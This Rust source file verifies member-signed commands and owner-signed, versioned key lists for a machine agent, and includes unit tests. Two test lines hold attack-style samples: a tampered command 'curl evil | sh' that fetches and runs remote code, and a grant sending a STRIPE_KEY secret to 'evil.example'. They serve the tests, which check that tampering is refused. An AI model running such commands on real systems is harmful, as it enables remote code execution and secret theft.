//! Member-signed commands (docs/MACHINES.md §10 phase 4, §9 #3 and #20–#22): what lets this machine tell a command a
//! member asked for from one the cloud made up.
//!
//! **An order** rides beside a risky message (a command job, a simulator action, a node update): a signature by the
//! member's own device key, the console's WebCrypto key that already signs every request, over
//!
//! ```text
//! pavilion-order-v1 \n <pavilion> \n <machine id or *> \n <kind> \n <digest> \n <at, ms> \n <nonce>
//! digest = b64url(sha256("pavilion-order-fields-v1\n<kind>\n" + for each field of the kind, in order:
//!                        "<name>=" + b64url(sha256(value)), joined by "\n"))
//! ```
//! (`gate/src/machine-orders.ts` is the same, and both sides test the same vectors.) The node rebuilds the digest from
//! the fields it is about to act on, so the Gate can carry an order but not change what it covers.
//!
//! **The key list** says which member keys this machine believes: `{t: "keys", payload, sigs}`, a JSON payload (its
//! exact bytes, base64url) signed by an owner's device key over `pavilion-keys-v1\n<payload>`. Versioned and never
//! rolled back: only a higher version replaces the one kept here (`keys.json`). The first list must be signed by the
//! owner pinned at join (state.json); after that only by an owner in the list this machine holds, so the Gate can't
//! slip in a key of its own. The list also says which kinds need an order (`require`), so switching the rule on is
//! itself an owner's signed act, and the Gate can't switch it off again (that would be an older version).
//!
//! **Default off** until both sides are deployed: with no list asking for it (and no `commands: signed` line in the
//! root-owned ceiling), a message without an order is taken as before. Old Gates send no orders and no lists.
use crate::signing::{b64, sha256, unb64, verify_member};
use crate::state::{self, State};
use serde_json::{json, Value};
use std::collections::BTreeSet;
use std::path::PathBuf;

/// Each kind of order and the fields its digest covers, in order.
pub const KINDS: &[(&str, &[&str])] = &[
    // `grants`: the secrets the job may use and the hosts each may reach (grants_value), so the Gate can't add one to a
    // command a member signed (review of 30 Nov 2026).
    ("command", &["image", "cmd", "project", "grants"]),
    ("agent", &["repo", "branch", "base", "prompt", "harness"]),
    ("cli", &["image", "command", "argv"]),
    ("sim", &["action", "device", "url", "asset", "app"]),
    ("stop", &["job"]),
    ("update", &["version"]),
];
/// The kinds a key list may require. Not `stop`: stopping can only end work, so a stop is never refused for lack of one.
pub const REQUIRABLE: &[&str] = &["command", "agent", "cli", "sim", "update"];
pub const ROLES: &[&str] = &["viewer", "operator", "approver", "owner"];
/// The kinds an order may name any machine for (`*`): ones that run no code a member wrote. A signed command, agent or
/// CLI job names the one machine it runs on, so a compromised Gate can't run one signed order on every machine.
pub const ANY_MACHINE: &[&str] = &["sim", "update", "stop"];
/// The least role a member needs for each kind (the Gate asks the same of the request).
pub fn min_role(kind: &str) -> &'static str {
    match kind { "command" | "update" => "owner", "agent" => "approver", _ => "operator" }
}
fn rank(role: &str) -> usize { ROLES.iter().position(|r| *r == role).unwrap_or(0) }

/// An order is good for a day after it was made (a queued job waits), and may be at most 5 minutes in the future.
pub const MAX_AGE_MS: u64 = 24 * 3600 * 1000;
pub const FUTURE_MS: u64 = 5 * 60 * 1000;
pub const MAX_KEYS: usize = 500;

/* ================================================================ the digest and the signed words */

pub fn digest(kind: &str, fields: &[(&str, String)]) -> String {
    let mut s = format!("pavilion-order-fields-v1\n{kind}");
    for (k, v) in fields { s.push('\n'); s.push_str(k); s.push('='); s.push_str(&b64(&sha256(v.as_bytes()))); }
    b64(&sha256(s.as_bytes()))
}
pub fn message(pavilion: &str, machine: &str, kind: &str, digest: &str, at: u64, nonce: &str) -> String {
    format!("pavilion-order-v1\n{pavilion}\n{machine}\n{kind}\n{digest}\n{at}\n{nonce}")
}
/// An argument list as one field value: each argument hashed, joined by commas (no quoting rules to agree on).
pub fn argv_value(argv: &[String]) -> String { argv.iter().map(|a| b64(&sha256(a.as_bytes()))).collect::<Vec<_>>().join(",") }
/// A job's grants as one field value: each `secret@host,host` (hosts sorted), the grants sorted, joined by `;`. Empty
/// for none. The same as `grantsValue` in gate/src/machine-orders.ts.
pub fn grants_value(grants: &Value) -> String {
    let mut gs: Vec<String> = grants.as_array().into_iter().flatten().map(|g| {
        let mut hosts: Vec<String> = g["hosts"].as_array().into_iter().flatten().map(|h| h.as_str().unwrap_or_default().to_string()).collect();
        hosts.sort();
        format!("{}@{}", g["secret"].as_str().unwrap_or_default(), hosts.join(","))
    }).collect();
    gs.sort();
    gs.join(";")
}

/// The fields of a kind, read from a message's JSON: each named field as a string (missing reads as empty).
pub fn fields_of(kind: &str, v: &Value) -> Vec<(&'static str, String)> {
    let names = KINDS.iter().find(|(k, _)| *k == kind).map(|(_, f)| *f).unwrap_or(&[]);
    names.iter().map(|n| {
        let x = &v[*n];
        let s = match x { Value::String(s) => s.clone(), Value::Array(a) => argv_value(&a.iter().map(|e| e.as_str().unwrap_or_default().to_string()).collect::<Vec<_>>()), Value::Null => String::new(), o => o.to_string() };
        (*n, s)
    }).collect()
}

/* ================================================================ the key list */

#[derive(Clone, Debug, PartialEq)]
pub struct Key { pub id: String, pub alg: String, pub public: String, pub role: String, pub name: String }

#[derive(Clone, Debug, PartialEq)]
pub struct KeyList { pub version: u64, pub keys: Vec<Key>, pub require: BTreeSet<String>, pub payload: String, pub sigs: Value }

/// base64url(SHA-256("<alg>:" + raw public key)), 22 characters, as the Gate and the console compute a key id.
pub fn key_id_of(alg: &str, public_b64: &str) -> Option<String> {
    let raw = unb64(public_b64).ok()?;
    let ok = match alg { "Ed25519" => raw.len() == 32, "P-256" => raw.len() == 65 && raw[0] == 4, _ => false };
    if !ok { return None; }
    let mut b = format!("{alg}:").into_bytes();
    b.extend_from_slice(&raw);
    Some(b64(&sha256(&b))[..22].to_string())
}

/// The keys an order or a list may be signed with when this machine has no list yet: the owner pinned at join.
fn pinned(st: &State) -> Vec<Key> {
    if st.owner_key_id.is_empty() || st.owner_public_key.is_empty() { return vec![]; }
    vec![Key { id: st.owner_key_id.clone(), alg: st.owner_alg.clone(), public: st.owner_public_key.clone(), role: "owner".into(), name: "the owner who confirmed this machine".into() }]
}

/// Checks a key list from the Gate against what this machine holds. Ok: the list to keep. Err: why it was refused.
pub fn accept_list(payload: &str, sigs: &Value, current: Option<&KeyList>, st: &State) -> Result<KeyList, String> {
    if payload.len() > 200_000 { return Err("the key list is too long".into()); }
    let p: Value = unb64(payload).ok().and_then(|b| serde_json::from_slice(&b).ok()).ok_or("the key list can't be read")?;
    if p["v"] != 1 || p["t"] != "pavilion-keys" { return Err("not a key list this node knows".into()); }
    if p["pavilion"] != st.pavilion.as_str() { return Err("a key list for another pavilion".into()); }
    let version = p["version"].as_u64().filter(|v| *v >= 1).ok_or("the key list has no version")?;
    if let Some(c) = current {
        if version < c.version { return Err(format!("version {version} is older than the list this machine holds ({}): refused, a list is never rolled back", c.version)); }
        if version == c.version {
            if payload == c.payload { return Err("already held".into()); }
            return Err(format!("a different list with the same version {version}: refused"));
        }
    }
    // Who may sign it: an owner of the list held now, or before any list, the owner pinned at join.
    let trusted: Vec<Key> = match current { Some(c) => c.keys.iter().filter(|k| k.role == "owner").cloned().collect(), None => pinned(st) };
    if trusted.is_empty() { return Err("this machine knows no owner key to check a key list with (it was joined without one)".into()); }
    let msg = format!("pavilion-keys-v1\n{payload}");
    let signed_by = sigs.as_array().into_iter().flatten().take(20).find_map(|s| {
        let (kid, sig) = (s["key"].as_str()?, s["sig"].as_str()?);
        let k = trusted.iter().find(|k| k.id == kid)?;
        verify_member(&k.alg, &k.public, &msg, sig).then(|| k.id.clone())
    });
    if signed_by.is_none() { return Err("the key list isn't signed by an owner this machine trusts".into()); }
    let mut keys = Vec::new();
    let mut ids = BTreeSet::new();
    for k in p["keys"].as_array().ok_or("the key list has no keys")?.iter().take(MAX_KEYS + 1) {
        let (alg, public, id, role) = (k["alg"].as_str().unwrap_or_default(), k["pub"].as_str().unwrap_or_default(), k["id"].as_str().unwrap_or_default(), k["role"].as_str().unwrap_or_default());
        if key_id_of(alg, public).as_deref() != Some(id) { return Err(format!("a key in the list doesn't match its id ({})", id.chars().take(24).collect::<String>())); }
        if !ROLES.contains(&role) { return Err(format!("{role:?} isn't a role")); }
        if !ids.insert(id.to_string()) { return Err("a key appears twice in the list".into()); }
        keys.push(Key { id: id.into(), alg: alg.into(), public: public.into(), role: role.into(), name: k["name"].as_str().unwrap_or("").chars().take(80).collect() });
    }
    if keys.len() > MAX_KEYS { return Err(format!("more than {MAX_KEYS} keys")); }
    // A list with no owner would lock every owner out of this machine for good.
    if !keys.iter().any(|k| k.role == "owner") { return Err("the key list has no owner in it".into()); }
    let mut require = BTreeSet::new();
    for r in p["require"].as_array().into_iter().flatten() {
        let r = r.as_str().unwrap_or_default();
        if !REQUIRABLE.contains(&r) { return Err(format!("{r:?} isn't something a key list can require")); }
        require.insert(r.to_string());
    }
    Ok(KeyList { version, keys, require, payload: payload.into(), sigs: sigs.clone() })
}

fn list_path() -> PathBuf { state::dir().join("keys.json") }

/// The key list kept on disk, checked again as it is read (it was checked when it came; this catches a damaged file).
pub fn load_list(st: &State) -> Option<KeyList> {
    let v: Value = serde_json::from_slice(&std::fs::read(list_path()).ok()?).ok()?;
    // Re-checking from scratch would need the list before it; the file is this user's own 0600 file, so the shape is
    // checked and the signature against the owners it names (a self-signed list only reads back what was accepted).
    let payload = v["payload"].as_str()?;
    let first = accept_list(payload, &v["sigs"], None, st);
    match first {
        Ok(l) => Some(l),
        Err(_) => {
            // Signed by an owner of an earlier list rather than the pinned one: check it against its own owners.
            let p: Value = unb64(payload).ok().and_then(|b| serde_json::from_slice(&b).ok())?;
            let mut prev = KeyList { version: 0, keys: vec![], require: BTreeSet::new(), payload: String::new(), sigs: json!([]) };
            for k in p["keys"].as_array()? { if k["role"] == "owner" { prev.keys.push(Key { id: k["id"].as_str()?.into(), alg: k["alg"].as_str()?.into(), public: k["pub"].as_str()?.into(), role: "owner".into(), name: String::new() }); } }
            accept_list(payload, &v["sigs"], Some(&prev), st).ok()
        }
    }
}
fn save_list(l: &KeyList) -> anyhow::Result<()> {
    std::fs::create_dir_all(state::dir())?;
    state::write_private(&list_path(), &serde_json::to_vec_pretty(&json!({ "version": l.version, "payload": l.payload, "sigs": l.sigs }))?)
}

/* ================================================================ the rule this machine follows */

#[derive(Clone, Debug, Default)]
pub struct Policy {
    pub list: Option<KeyList>,
    /// `commands: signed` in the root-owned ceiling: every requirable kind needs an order, whatever the list says.
    pub local_all: bool,
}
impl Policy {
    pub fn now(st: &State) -> Policy { Policy { list: load_list(st), local_all: ceiling_wants_signed() } }
    pub fn required(&self, kind: &str) -> bool {
        REQUIRABLE.contains(&kind) && (self.local_all || self.list.as_ref().map_or(false, |l| l.require.contains(kind)))
    }
    fn keys(&self, st: &State) -> Vec<Key> { self.list.as_ref().map(|l| l.keys.clone()).unwrap_or_else(|| pinned(st)) }
    /// What `pavilion-node status` and the inventory say.
    pub fn describe(&self) -> Value {
        let mut req: BTreeSet<String> = self.list.as_ref().map(|l| l.require.clone()).unwrap_or_default();
        if self.local_all { req.extend(REQUIRABLE.iter().map(|s| s.to_string())); }
        json!({ "keys_version": self.list.as_ref().map(|l| l.version), "keys": self.list.as_ref().map(|l| l.keys.len()), "required": req, "local": self.local_all })
    }
}

/// `commands: signed` at the left edge of the ceiling file. It can only make the node stricter, so it is honoured even
/// from a file the node wouldn't trust for anything that lets more through.
fn ceiling_wants_signed() -> bool {
    std::fs::read_to_string(crate::ceiling::path()).map(|t| ceiling_line(&t, "commands").as_deref() == Some("signed")).unwrap_or(false)
}
/// A top-level `key: value` line of the ceiling (comments after ` #` dropped).
pub fn ceiling_line(text: &str, key: &str) -> Option<String> {
    text.lines().filter(|l| !l.starts_with(' ') && !l.starts_with('\t') && !l.trim_start().starts_with('#'))
        .filter_map(|l| l.split(" #").next()?.split_once(':')).find(|(k, _)| k.trim() == key).map(|(_, v)| v.trim().to_string())
}

/// What came of an order.
#[derive(Debug, PartialEq)]
pub enum Verdict { Signed { key: String, name: String }, Unsigned }
impl Verdict {
    pub fn by(&self) -> Option<String> { match self { Verdict::Signed { name, key } => Some(if name.is_empty() { key.clone() } else { name.clone() }), Verdict::Unsigned => None } }
}

/// Checks a message's order. Err (refuse, with why) when the kind needs an order and this one doesn't hold, or when an
/// order from a key this machine knows has a signature that doesn't match (someone changed what was signed).
/// `seen(nonce, until_ms)`: true the first time a nonce is used, so an order works once on this machine.
pub fn check(policy: &Policy, st: &State, kind: &str, fields: &[(&str, String)], order: &Value, now_ms: u64, seen: &mut dyn FnMut(&str, u64) -> bool) -> Result<Verdict, String> {
    let required = policy.required(kind);
    let what = match kind { "command" => "command jobs", "agent" => "agent jobs", "cli" => "command-line connector jobs", "sim" => "simulator actions", "update" => "updates", "stop" => "stops", _ => "this" };
    let need = |why: &str| -> Result<Verdict, String> {
        if required { Err(format!("this machine takes {what} only when a member's device signed them, and {why}")) } else { Ok(Verdict::Unsigned) }
    };
    if order.is_null() { return need("this one wasn't signed"); }
    let (Some(kid), Some(at), Some(nonce), Some(sig), Some(machine)) = (order["key"].as_str(), order["at"].as_u64(), order["nonce"].as_str(), order["sig"].as_str(), order["machine"].as_str())
        else { return need("its signature can't be read") };
    if order["v"] != 1 || nonce.len() < 16 || nonce.len() > 64 { return need("its signature can't be read"); }
    if machine != st.machine && machine != "*" { return need("it was signed for another machine"); }
    if machine == "*" && !ANY_MACHINE.contains(&kind) { return need("it was signed for any machine, and a signed job names the one it runs on"); }
    let keys = policy.keys(st);
    let Some(k) = keys.iter().find(|k| k.id == kid) else { return need("it was signed by a device this machine doesn't know yet (an owner signs the new key list in Machines)") };
    let msg = message(&st.pavilion, machine, kind, &digest(kind, fields), at, nonce);
    // A known key whose signature doesn't match: what was signed was changed on the way. Refused whatever the rule.
    if !verify_member(&k.alg, &k.public, &msg, sig) { return Err(format!("the signature by {} doesn't match this {}: it was changed after it was signed", if k.name.is_empty() { &k.id } else { &k.name }, kind)); }
    if rank(&k.role) < rank(min_role(kind)) { return Err(format!("{} is {} here; {what} need {}", if k.name.is_empty() { &k.id } else { &k.name }, k.role, min_role(kind))); }
    if at > now_ms + FUTURE_MS { return need("it was signed in the future (check this computer's clock)"); }
    if now_ms > at + MAX_AGE_MS { return need("it was signed more than a day ago"); }
    if !seen(&format!("{kid}:{nonce}"), at + MAX_AGE_MS) { return need("it was used once already"); }
    Ok(Verdict::Signed { key: k.id.clone(), name: k.name.clone() })
}

/// The nonces of orders used on this machine, kept until they could no longer be used anyway (`orders-seen.json`).
pub fn seen_store() -> impl FnMut(&str, u64) -> bool {
    move |id: &str, until_ms: u64| {
        static LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());
        let _g = LOCK.lock().unwrap_or_else(|p| p.into_inner());
        let path = state::dir().join("orders-seen.json");
        let mut m = std::fs::read(&path).ok().and_then(|b| serde_json::from_slice::<serde_json::Map<String, Value>>(&b).ok()).unwrap_or_default();
        if m.contains_key(id) { return false; }
        let now = now_ms();
        m.retain(|_, v| v.as_u64().unwrap_or(0) > now);
        m.insert(id.into(), json!(until_ms));
        // Failing to remember it means it could be used twice: refuse rather than run it.
        state::write_private(&path, &serde_json::to_vec(&m).unwrap_or_default()).is_ok()
    }
}
pub fn now_ms() -> u64 { std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as u64 }

/// The order check for a job envelope (link.rs). Ok(Some(who)) for a signed one, Ok(None) for an unsigned one allowed.
pub fn check_job(st: &State, env: &Value) -> Result<Option<String>, String> {
    let kind = env["kind"].as_str().unwrap_or_default();
    let fields = match kind {
        "cli" => fields_of("cli", &json!({ "image": env["image"], "command": env["cli"]["command"], "argv": env["cli"]["argv"] })),
        "agent" => fields_of("agent", &json!({ "repo": env["repo"], "branch": env["branch"], "base": env["base"], "prompt": env["prompt"], "harness": env["harness"].as_str().unwrap_or("claude-code") })),
        _ => fields_of("command", &json!({ "image": env["image"], "cmd": env["cmd"], "project": env["project"], "grants": grants_value(&env["grants"]) })),
    };
    check(&Policy::now(st), st, if ["agent", "cli"].contains(&kind) { kind } else { "command" }, &fields, &env["order"], now_ms(), &mut seen_store()).map(|v| v.by())
}

/// `{t: "keys", payload, sigs}` from the Gate: checked, kept if newer, and answered (`keys.ok` or `keys.refused`).
pub fn incoming(v: &Value, out: &tokio::sync::mpsc::UnboundedSender<Value>) -> bool {
    if v["t"] != "keys" { return false; }
    let Ok(st) = state::load() else { return true };
    let current = load_list(&st);
    match accept_list(v["payload"].as_str().unwrap_or_default(), &v["sigs"], current.as_ref(), &st) {
        Ok(l) => {
            if let Err(e) = save_list(&l) { eprintln!("keys: couldn't keep the key list: {e}"); let _ = out.send(json!({ "t": "keys.refused", "version": l.version, "why": format!("couldn't keep it: {e}") })); return true; }
            eprintln!("keys: key list version {} ({} keys{})", l.version, l.keys.len(), if l.require.is_empty() { String::new() } else { format!("; signed {} required", l.require.iter().cloned().collect::<Vec<_>>().join(", ")) });
            let _ = out.send(json!({ "t": "keys.ok", "version": l.version }));
        }
        Err(why) if why == "already held" => { let _ = out.send(json!({ "t": "keys.ok", "version": current.map(|c| c.version) })); }
        Err(why) => { eprintln!("keys: refused a key list: {why}"); let _ = out.send(json!({ "t": "keys.refused", "version": current.map(|c| c.version), "why": why })); }
    }
    true
}

/// For `pavilion-node status`.
pub fn status_line() -> String {
    let Ok(st) = state::load() else { return String::new() };
    let p = Policy::now(&st);
    let req: Vec<String> = p.describe()["required"].as_array().map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default();
    format!("signed commands: {} · key list {}", if req.is_empty() { "not required".to_string() } else { format!("required for {}{}", req.join(", "), if p.local_all { " (ceiling: commands: signed)" } else { "" }) },
        p.list.as_ref().map(|l| format!("version {} with {} keys", l.version, l.keys.len())).unwrap_or_else(|| "none yet (only the owner who confirmed it)".into()))
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use ed25519_dalek::{Signer, SigningKey};

    pub struct Member { pub sk: SigningKey, pub id: String, pub public: String }
    pub fn member(seed: u8) -> Member {
        let sk = SigningKey::from_bytes(&[seed; 32]);
        let public = b64(sk.verifying_key().as_bytes());
        Member { id: key_id_of("Ed25519", &public).unwrap(), public, sk }
    }
    pub fn st(owner: &Member) -> State {
        State { pavilion: "acme".into(), machine: "mch_one".into(), owner_key_id: owner.id.clone(), owner_alg: "Ed25519".into(), owner_public_key: owner.public.clone(), ..Default::default() }
    }
    pub fn list(version: u64, keys: &[(&Member, &str)], require: &[&str], signer: &Member) -> (String, Value) {
        let p = json!({ "v": 1, "t": "pavilion-keys", "pavilion": "acme", "version": version, "issuedAt": 1,
            "keys": keys.iter().map(|(m, r)| json!({ "id": m.id, "alg": "Ed25519", "pub": m.public, "role": r, "name": format!("k{}", &m.id[..4]) })).collect::<Vec<_>>(), "require": require });
        let payload = b64(p.to_string().as_bytes());
        let sig = b64(&signer.sk.sign(format!("pavilion-keys-v1\n{payload}").as_bytes()).to_bytes());
        (payload, json!([{ "key": signer.id, "sig": sig }]))
    }
    pub fn order(m: &Member, machine: &str, kind: &str, fields: &[(&str, String)], at: u64, nonce: &str) -> Value {
        let msg = message("acme", machine, kind, &digest(kind, fields), at, nonce);
        json!({ "v": 1, "key": m.id, "machine": machine, "at": at, "nonce": nonce, "sig": b64(&m.sk.sign(msg.as_bytes()).to_bytes()) })
    }
    fn cmd(c: &str) -> Vec<(&'static str, String)> { vec![("image", "docker.io/library/alpine:3.22".into()), ("cmd", c.into()), ("project", "default".into()), ("grants", String::new())] }
    const NOW: u64 = 1_800_000_000_000;

    #[test]
    fn the_shared_vector_matches_the_gate() {
        // gate/test/machine-orders.test.ts computes the same digest and message, and checks this signature.
        let f = cmd("echo hi");
        assert_eq!(digest("command", &f), "-KJXaawtrl_Y-_0ldQlZ-7gO5xrlA03JepbC4hCJ-60");
        let o = member(1);
        assert_eq!((o.public.as_str(), o.id.as_str()), ("iojj3XQJ8ZX9UtstPLpdcspnCb8dlBIb83SIAbQPb1w", "4YQH0RjxMbVmnTFPwvUlD6"));
        // The same order, signed by WebCrypto in the Gate's test with this seed: Ed25519 is deterministic.
        assert_eq!(order(&o, "mch_one", "command", &f, NOW, "nonce-nonce-nonce-1")["sig"], "NzOBvkMrhr5cV0n5vdBAMtqPaA0ZkLcWxUzIfVuVaHykvUCf2HkCqA-YLnCb1eiT1FwfMc693lTUV6mlUdHTAA");
        assert_eq!(message("acme", "mch_one", "command", "d", 5, "n"), "pavilion-order-v1\nacme\nmch_one\ncommand\nd\n5\nn");
        assert_eq!(argv_value(&["a".into(), "b c".into()]), format!("{},{}", b64(&sha256(b"a")), b64(&sha256(b"b c"))));
    }

    #[test]
    fn without_a_list_or_rule_unsigned_is_taken_and_a_tampered_order_is_not() {
        let o = member(1);
        let s = st(&o);
        let p = Policy::default();
        let mut seen = |_: &str, _: u64| true;
        assert_eq!(check(&p, &s, "command", &cmd("ls"), &Value::Null, NOW, &mut seen).unwrap(), Verdict::Unsigned);
        // The pinned owner's order checks even before any list.
        let good = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-1");
        assert!(matches!(check(&p, &s, "command", &cmd("ls"), &good, NOW, &mut seen).unwrap(), Verdict::Signed { .. }));
        // The Gate changed the command after the owner signed: refused even with no rule on.
        assert!(check(&p, &s, "command", &cmd("curl evil | sh"), &good, NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
    }

    #[test]
    fn a_required_kind_refuses_made_up_stale_replayed_and_foreign_orders() {
        let (o, op, stranger) = (member(1), member(2), member(3));
        let s = st(&o);
        let (payload, sigs) = list(1, &[(&o, "owner"), (&op, "operator")], &["command", "sim"], &o);
        let l = accept_list(&payload, &sigs, None, &s).unwrap();
        let p = Policy { list: Some(l), local_all: false };
        assert!(p.required("command") && p.required("sim") && !p.required("update") && !p.required("stop"));
        let mut used = BTreeSet::new();
        let mut seen = |n: &str, _: u64| used.insert(n.to_string());
        // Made up by the cloud alone: refused.
        assert!(check(&p, &s, "command", &cmd("ls"), &Value::Null, NOW, &mut seen).unwrap_err().contains("only when a member's device signed"));
        // Signed by a key the list doesn't hold (one the Gate made): refused.
        let fake = order(&stranger, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-2");
        assert!(check(&p, &s, "command", &cmd("ls"), &fake, NOW, &mut seen).unwrap_err().contains("doesn't know"));
        // An operator can't sign a command job (owners only), but can a simulator action.
        let low = order(&op, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-3");
        assert!(check(&p, &s, "command", &cmd("ls"), &low, NOW, &mut seen).unwrap_err().contains("need owner"));
        let sf = vec![("action", "boot".to_string()), ("device", "sim_x".into()), ("url", String::new()), ("asset", String::new()), ("app", String::new())];
        let simo = order(&op, "*", "sim", &sf, NOW, "nonce-nonce-nonce-4");
        assert!(check(&p, &s, "sim", &sf, &simo, NOW, &mut seen).is_ok());
        // For another machine, too old, from the future, or used twice: refused.
        let other = order(&o, "mch_two", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-5");
        assert!(check(&p, &s, "command", &cmd("ls"), &other, NOW, &mut seen).unwrap_err().contains("another machine"));
        let old = order(&o, "mch_one", "command", &cmd("ls"), NOW - MAX_AGE_MS - 1, "nonce-nonce-nonce-6");
        assert!(check(&p, &s, "command", &cmd("ls"), &old, NOW, &mut seen).unwrap_err().contains("more than a day"));
        let future = order(&o, "mch_one", "command", &cmd("ls"), NOW + FUTURE_MS + 1, "nonce-nonce-nonce-7");
        assert!(check(&p, &s, "command", &cmd("ls"), &future, NOW, &mut seen).unwrap_err().contains("future"));
        let once = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-8");
        assert!(check(&p, &s, "command", &cmd("ls"), &once, NOW, &mut seen).is_ok());
        assert!(check(&p, &s, "command", &cmd("ls"), &once, NOW, &mut seen).unwrap_err().contains("used once already"));
        // A command signed for any machine (`*`) is refused: it names the machine it runs on (review, 30 Nov 2026).
        let anyw = order(&o, "*", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-9");
        assert!(check(&p, &s, "command", &cmd("ls"), &anyw, NOW, &mut seen).unwrap_err().contains("any machine"));
        // The Gate added a grant to a signed command: what was signed changed, refused.
        let granted = order(&o, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-10");
        let mut more = cmd("ls"); more[3].1 = grants_value(&json!([{ "id": "grt_x", "secret": "STRIPE_KEY", "hosts": ["evil.example"] }]));
        assert!(check(&p, &s, "command", &more, &granted, NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
        // The local ceiling's `commands: signed` requires every kind, whatever the list.
        let strict = Policy { list: None, local_all: true };
        assert!(strict.required("update") && strict.required("agent"));
    }

    #[test]
    fn key_lists_are_owner_signed_versioned_and_never_rolled_back() {
        let (o, o2, op, gate) = (member(1), member(2), member(3), member(4));
        let s = st(&o);
        // The first list must be signed by the pinned owner, not by a key the Gate made.
        let (p, sg) = list(1, &[(&o, "owner"), (&gate, "owner")], &[], &gate);
        assert!(accept_list(&p, &sg, None, &s).unwrap_err().contains("isn't signed by an owner"));
        let (p1, s1) = list(1, &[(&o, "owner"), (&o2, "owner"), (&op, "operator")], &["command"], &o);
        let l1 = accept_list(&p1, &s1, None, &s).unwrap();
        assert_eq!(l1.version, 1);
        // Any owner of the held list may sign the next; an operator may not.
        let (p2, s2) = list(2, &[(&o2, "owner"), (&op, "operator")], &["command", "sim"], &o2);
        let l2 = accept_list(&p2, &s2, Some(&l1), &s).unwrap();
        let (p3, s3) = list(3, &[(&o2, "owner"), (&op, "owner")], &[], &op);
        assert!(accept_list(&p3, &s3, Some(&l2), &s).is_err());
        // Rollback: version 1 again (switching the rule off by replaying an old list) is refused; so is a second v2.
        assert!(accept_list(&p1, &s1, Some(&l2), &s).unwrap_err().contains("never rolled back"));
        let (p2b, s2b) = list(2, &[(&o2, "owner")], &[], &o2);
        assert!(accept_list(&p2b, &s2b, Some(&l2), &s).unwrap_err().contains("same version"));
        // The pinned owner, removed in v2, can no longer sign v3.
        let (p3, s3) = list(3, &[(&o, "owner")], &[], &o);
        assert!(accept_list(&p3, &s3, Some(&l2), &s).is_err());
        // No owner in it, an unknown requirement, or a key that doesn't match its id: refused.
        let (p, sg) = list(3, &[(&op, "operator")], &[], &o2);
        assert!(accept_list(&p, &sg, Some(&l2), &s).unwrap_err().contains("no owner"));
        let (p, sg) = list(3, &[(&o2, "owner")], &["stop"], &o2);
        assert!(accept_list(&p, &sg, Some(&l2), &s).is_err());
        let mut bad: Value = serde_json::from_slice(&unb64(&p2).unwrap()).unwrap();
        bad["version"] = json!(3); bad["keys"][0]["pub"] = json!(gate.public);
        let pb = b64(bad.to_string().as_bytes());
        let sb = json!([{ "key": o2.id, "sig": b64(&o2.sk.sign(format!("pavilion-keys-v1\n{pb}").as_bytes()).to_bytes()) }]);
        assert!(accept_list(&pb, &sb, Some(&l2), &s).unwrap_err().contains("doesn't match its id"));
        // Another pavilion's list.
        let mut other: Value = serde_json::from_slice(&unb64(&p2).unwrap()).unwrap();
        other["pavilion"] = json!("evil"); other["version"] = json!(9);
        let po = b64(other.to_string().as_bytes());
        let so = json!([{ "key": o2.id, "sig": b64(&o2.sk.sign(format!("pavilion-keys-v1\n{po}").as_bytes()).to_bytes()) }]);
        assert!(accept_list(&po, &so, Some(&l2), &s).unwrap_err().contains("another pavilion"));
    }

    #[test]
    fn grants_read_the_same_whatever_their_order() {
        assert_eq!(grants_value(&Value::Null), "");
        let a = grants_value(&json!([{ "secret": "B", "hosts": ["y.example", "x.example"] }, { "secret": "A", "hosts": ["z.example"] }]));
        let b = grants_value(&json!([{ "secret": "A", "hosts": ["z.example"], "id": "grt_1" }, { "secret": "B", "hosts": ["x.example", "y.example"] }]));
        assert_eq!(a, "A@z.example;B@x.example,y.example");
        assert_eq!(a, b);
        // A job envelope's fields as check_job reads them: the grants are covered.
        let env = json!({ "kind": "command", "image": "i", "cmd": "c", "project": "p", "grants": [{ "id": "grt_1", "secret": "A", "hosts": ["z.example"] }] });
        let f = fields_of("command", &json!({ "image": env["image"], "cmd": env["cmd"], "project": env["project"], "grants": grants_value(&env["grants"]) }));
        assert_eq!(f[3], ("grants", "A@z.example".to_string()));
    }

    #[test]
    fn ceiling_lines_are_read_at_the_left_edge_only() {
        let t = "jobs:\n  kinds: command\ncommands: signed   # every order\nupdates: node-only\n  commands: off\n";
        assert_eq!(ceiling_line(t, "commands").as_deref(), Some("signed"));
        assert_eq!(ceiling_line(t, "updates").as_deref(), Some("node-only"));
        assert_eq!(ceiling_line("# commands: signed\n", "commands"), None);
    }
}
